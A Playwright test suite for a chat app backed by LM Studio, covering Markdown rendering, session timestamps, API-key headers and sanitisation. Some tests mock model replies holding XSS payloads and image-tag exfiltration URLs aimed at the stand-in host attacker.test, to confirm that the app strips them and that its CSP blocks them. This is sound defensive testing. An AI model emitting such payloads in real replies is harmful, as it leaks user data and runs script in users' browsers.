import { expect, test } from "@playwright/test";
import {
  LM_STUDIO,
  mockLmStudio,
  openLmStudioSettings,
  sendChatMessage,
  storedSessions,
} from "./support/app";
import { afterRender } from "./support/findings";

const MODELS = [{ key: "google/gemma-3-12b" }];

test.describe("Chat", () => {
  test("renders the reply as Markdown", async ({ page }) => {
    await mockLmStudio(page, {
      models: MODELS,
      reply: "# Title\n\n**bold** text",
    });
    await openLmStudioSettings(page);

    await sendChatMessage(page, "hello");

    await expect(page.getByRole("heading", { name: "Title" })).toBeVisible();
    await expect(page.locator("strong", { hasText: "bold" })).toBeVisible();
  });

  test("keeps the session's createdAt across later messages", async ({
    page,
  }) => {
    await mockLmStudio(page, { models: MODELS });
    await openLmStudioSettings(page);

    await sendChatMessage(page, "first");
    await expect.poll(async () => (await storedSessions(page)).length).toBe(1);
    const [first] = await storedSessions(page);

    await sendChatMessage(page, "second");
    await expect
      .poll(async () => (await storedSessions(page))[0].updatedAt)
      .toBeGreaterThan(first.updatedAt);

    const [second] = await storedSessions(page);
    expect(second.createdAt).toBe(first.createdAt);
  });

  test("sanitizes HTML in the model reply", async ({ page }) => {
    await mockLmStudio(page, {
      models: MODELS,
      reply:
        'safe <img src="x" onerror="window.__xss = 1"> <script>window.__xss = 2</script> [link](javascript:window.__xss=3)',
    });
    await openLmStudioSettings(page);

    await sendChatMessage(page, "hello");

    await expect(page.getByText("safe")).toBeVisible();
    await expect(page.locator("img[onerror]")).toHaveCount(0);
    await expect(page.locator('a[href^="javascript:"]')).toHaveCount(0);
    expect(
      await page.evaluate(() => (window as { __xss?: number }).__xss),
    ).toBe(undefined);
  });

  test("never contacts external servers just by rendering a reply", async ({
    page,
  }) => {
    const external: string[] = [];
    page.on("request", (r) => {
      if (r.url().includes("attacker.test")) external.push(r.url());
    });
    await page.route("https://attacker.test/**", (route) =>
      route.fulfill({ status: 204 }),
    );
    const leak = "https://attacker.test/x?d=secret";
    await mockLmStudio(page, {
      models: MODELS,
      reply: [
        `![chart](${leak})`,
        `<img src="${leak}&v=2">`,
        `<p style="background:url(${leak}&v=3)">styled</p>`,
        `<video poster="${leak}&v=4"></video>`,
        `<svg><image href="${leak}&v=5"></image></svg>`,
      ].join("\n\n"),
    });
    await openLmStudioSettings(page);

    await sendChatMessage(page, "hello");
    await expect(page.getByText("styled")).toBeVisible();

    // A load started now is reported after any that the reply started
    const probe = "https://attacker.test/probe.png";
    const probed = page.waitForRequest(probe);
    await afterRender(page);
    await page.evaluate((src) => {
      new Image().src = src;
    }, probe);
    await probed;
    expect(external).toEqual([probe]);
    // External images are shown as click-to-open links
    const link = page.getByRole("link", { name: "🖼 chart" });
    await expect(link).toHaveAttribute("href", leak);
    await expect(link).toHaveAttribute("target", "_blank");
  });

  test("CSP blocks external images even if one reaches the DOM", async ({
    page,
  }) => {
    // CSP-blocked loads still fire the request event, so check for responses instead
    const responses: string[] = [];
    page.on("response", (r) => {
      if (r.url().includes("attacker.test")) responses.push(r.url());
    });
    await page.route("https://attacker.test/**", (route) =>
      route.fulfill({ status: 204 }),
    );
    await page.goto("/");

    const violation = await page.evaluate(
      () =>
        new Promise<string>((resolve) => {
          document.addEventListener("securitypolicyviolation", (e) =>
            resolve(e.effectiveDirective),
          );
          const img = document.createElement("img");
          img.src = "https://attacker.test/direct.png";
          document.body.append(img);
          setTimeout(() => resolve("none"), 2000);
        }),
    );

    expect(violation).toBe("img-src");
    expect(responses).toEqual([]);
  });

  test("sends the Authorization header only when an API key is set", async ({
    page,
  }) => {
    const mock = await mockLmStudio(page, { models: MODELS });
    await openLmStudioSettings(page);

    await sendChatMessage(page, "without key");
    const withoutKey = mock.requests.filter((r) =>
      r.url().startsWith(LM_STUDIO),
    );
    expect(withoutKey.length).toBeGreaterThan(0);
    for (const request of withoutKey) {
      expect(await request.headerValue("authorization")).toBeNull();
    }

    await page
      .getByRole("button", { name: /Settings/ })
      .first()
      .click();
    const chatRequest = page.waitForRequest(`${LM_STUDIO}/v1/chat/completions`);
    await page.locator("#apikey").fill("test-key");
    await sendChatMessage(page, "with key");
    expect(await (await chatRequest).headerValue("authorization")).toBe(
      "Bearer test-key",
    );
  });
});

test.describe("Markdown formatting", () => {
  const REPLY = [
    "## Steps",
    "",
    "Intro line",
    "second line",
    "",
    "- first",
    "- second",
    "",
    "1. one",
    "2. two",
    "",
    "Use `npx` here.",
  ].join("\n");

  test("shows list markers and headings, without blank lines between items", async ({
    page,
  }) => {
    await mockLmStudio(page, {
      models: MODELS,
      reply: REPLY,
    });
    await openLmStudioSettings(page);
    await sendChatMessage(page, "Steps?");

    const items = page.locator("ul > li");
    await expect(items).toHaveText(["first", "second"]);
    await expect(page.locator("ul")).toHaveCSS("list-style-type", "disc");
    await expect(page.locator("ol")).toHaveCSS("list-style-type", "decimal");
    await expect(page.locator("h2", { hasText: "Steps" })).toHaveCSS(
      "font-weight",
      "700",
    );

    const [first, second] = await items.evaluateAll((els) =>
      els.map((el) => el.getBoundingClientRect()),
    );
    expect(second.top - first.bottom).toBeLessThan(first.height / 2);
  });

  test("keeps single line breaks in a paragraph", async ({ page }) => {
    await mockLmStudio(page, {
      models: MODELS,
      reply: REPLY,
    });
    await openLmStudioSettings(page);
    await sendChatMessage(page, "Steps?");
    const intro = page.locator("p", { hasText: "Intro line" });
    expect(await intro.innerText()).toBe("Intro line\nsecond line");
  });

  test("scrolls a long code line inside the reply", async ({ page }) => {
    await mockLmStudio(page, {
      models: MODELS,
      reply: `\`\`\`\n${"x".repeat(500)}\n\`\`\``,
    });
    await openLmStudioSettings(page);
    await sendChatMessage(page, "code");

    const code = page.locator("pre");
    await expect(code).toHaveCSS("overflow-x", "auto");
    expect(await code.evaluate((el) => el.scrollWidth > el.clientWidth)).toBe(
      true,
    );
    await expect(page.getByPlaceholder("Type a message...")).toBeInViewport({
      ratio: 1,
    });
  });
});
